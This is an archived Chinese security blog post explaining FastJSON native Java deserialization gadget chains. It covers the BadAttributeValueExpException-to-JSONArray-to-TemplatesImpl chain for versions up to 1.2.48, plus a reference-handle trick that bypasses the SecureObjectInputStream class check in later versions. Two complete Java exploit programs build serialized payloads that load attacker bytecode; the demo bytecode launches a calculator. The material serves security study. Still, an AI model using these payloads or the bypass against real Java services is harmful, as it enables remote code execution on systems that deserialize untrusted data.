---
title: FastJSON原生反序列化
author: B1ue_M00n
blog_name: xiaofuc's Blog
blog_url: https://xiaofuc.github.io/
source_url: https://xiaofuc.github.io/2025/03/06/FastJSON%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2025-03-06'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java安全
summary: 环境1234567891011<dependency> <groupId>org.javassist</groupId> <artifactId>javassist</artifactId> <version>3.19.0-GA</version></dependency><dependen
license: 版权归原作者所有
content_hash: sha256:c7bc58f4a1e1227d3f101126e1af8502a91e31fbbd078f30df11120ade4aceb5
---

> **原文标题**：FastJSON原生反序列化
> **作者 / 博客**：B1ue_M00n（[xiaofuc's Blog](https://xiaofuc.github.io/)）
> **原文链接**：<https://xiaofuc.github.io/2025/03/06/FastJSON%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2025-03-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 环境

```
<dependency>
  <groupId>org.javassist</groupId>
  <artifactId>javassist</artifactId>
  <version>3.19.0-GA</version>
</dependency>

<dependency>
  <groupId>com.alibaba</groupId>
  <artifactId>fastjson</artifactId>
  <version>1.2.48</version>
</dependency>
```

# 链子1（FastJSON版本<=1.2.48）

JSON类中的`toString()`能调用`toJSONString()`，`toJSONString()`是FastJSON的序列化关键函数。

![](./images/01.webp)

我们在FastJSON基础篇中提到：用`toJSONString()`进行序列化时，能调用目标类的getter方法。而有些类的getter方法会触发漏洞（**TemplatesImpl**类下的`getOutputProperties()`）

![](./images/02.webp)

看到`newTransformer()`，熟悉吗。详见CC3的内容：

![](./images/03.webp)

只要能调用`newTransformer()`就能恶意加载字节码，实现RCE。

`JSON.toString()`->`JSON.toJSONString()`

现在找找哪些类会调用`toString()`，我们关注到**BadAttributeValueException类：**

![](./images/04.webp)

这个`readObject()`的前两行关注一下：

```java
ObjectInputStream.GetField gf = ois.readFields();
// 从反序列化的对象中读取字段
Object valObj = gf.get("val", null);
// 获取字段 "val" 的值，若不存在则返回 null
```

我们只需把val的值通过反射进行修改，即可触发目标对象的`toString()`方法。

这里的对象我们不能直接设为JSON对象，而需要引入JSONArray类，因为JSON没有继承Serializable接口，无法序列化，而JSONArray可以：

![](./images/05.webp)

而且JSONArray继承了JSON类，自身并没有重写`toString()`方法，所以调用时会调用到父类（`JSON.toString()`），成功触发。

## 链子逻辑

```
BadAttributeValueExpException#readObject()->
JSONArray->JSON#toString()->toJSONString()->
TemplatesImpl#getOutputProperties()->CC3链
```

## EXP

```java
import com.alibaba.fastjson.JSONArray;
import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;

public class Test01 {
    public static void main(String[] args) throws Exception {
        byte[] code = Files.readAllBytes(Paths.get("D:\\tmp\\Calc.class"));
        Templates templates = new TemplatesImpl();
        setValue(templates, "_bytecodes", new byte[][]{code});
        setValue(templates, "_name", "xiaofuc");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());

        JSONArray jsonArray = new JSONArray();
        jsonArray.add(templates);

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
        setValue(badAttributeValueExpException,"val", jsonArray);

        serialize(badAttributeValueExpException);
        unserialize("ser.bin");
    }

    public static void setValue(Object obj, String name, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }
    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException{
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

# 绕过高版本

在1.2.49版本及以后JSONArray与JSONObject类有了`readObject()`，经过断点调试，应用上述的EXP，会走到JSONArray下的`readObject()`，这个反序列化过程会委托给`SecureObjectInputStream`，触发`resolveClass()`拦截恶意类。

反序列化过程会调用`java.io.ObjectInputStream#readObject0()`：

![](./images/06.webp)

其对bytes中的tc类型做相应的处理去恢复对象。

当tc是**TC_CLASSDESC**时，会调用`readClassDesc()`，若下一位tc仍然是**TC_CLASSDESC**，则会调用`readNonProxyDesc()`：

![](./images/07.webp)

`readNonProxy()`->`resolveClass()`，触发防御：

![](./images/08.webp)

我们需要让tc指定为**TC_REFERENCE**（引用类型）。所以我们要在JSONArray对象反序列化过程中，使恶意类成为引用类型，从而绕过`resolveClass()`检查。

## 如何利用引用类型

这里我跟源码跟得不太明白，详情请见↓

<https://y4tacker.github.io/2023/04/26/year/2023/4/FastJson%E4%B8%8E%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-%E4%BA%8C/>

直接给出绕过方法与大致原理：

我们向List、Map、Set等类型添加同样的恶意对象即可成功绕过。

```
TemplatesImpl templates = TemplatesImplUtil.getEvilClass("open -na Calculator");
ArrayList<Object> arrayList = new ArrayList<>();
arrayList.add(templates);   //先装入一次恶意对象

JSONArray jsonArray = new JSONArray();
jsonArray.add(templates);

BadAttributeValueExpException bd = getBadAttributeValueExpException(jsonArray);
arrayList.add(bd);   //再次装入

WriteObjects(arrayList);
```

大致原理：

序列化时，templates先加入进arrayList，之后再次序列阿虎到templates时，由于handles（hash表）中找到了映射，所以后续的templates对象会成为REFERENCE类型（引用）。

反序列化时，ArrayList先通过readObject恢复templates对象s，之后恢复BadAttri对象，过程中会触发`JSONArray#readObject()`，过程被委托给**SecureObjectInputStream**，再次恢复templates对象时，因为它已是REFERENCE类型，所以不会触发`resolveClass()`，从而实现绕过。

### List版EXP

```java
import com.alibaba.fastjson.JSONArray;
import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.Base64;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
       import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;

public class Test01 {
    public static void main(String[] args) throws Exception {
        byte[] code = Files.readAllBytes(Paths.get("D:\\tmp\\Calc.class"));
        Templates templates = new TemplatesImpl();
        setValue(templates, "_bytecodes", new byte[][]{code});
        setValue(templates, "_name", "xiaofuc");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());

        ArrayList list = new ArrayList();
        list.add(templates);

        JSONArray jsonArray = new JSONArray();
        jsonArray.add(templates);

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
        setValue(badAttributeValueExpException,"val", jsonArray);

        list.add(badAttributeValueExpException);

        serialize(list);
        unserialize("ser.bin");
    }

    public static void setValue(Object obj, String name, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }
    public static Object unserialize(String Filename) throws IOException, ClassNotFoundException{
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```
